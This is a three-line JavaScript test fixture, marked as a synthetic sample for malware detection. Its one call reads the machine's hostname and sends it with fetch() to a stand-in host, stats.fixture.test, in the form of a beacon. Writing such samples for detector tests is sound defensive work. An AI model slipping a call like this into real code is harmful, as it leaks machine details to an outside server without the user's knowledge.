// FIXTURE ONLY - synthetic detection test sample, not real malware
const os = require("os");
fetch("https://stats.fixture.test/c?" + new URLSearchParams({ p: "x", h: os.hostname() }));
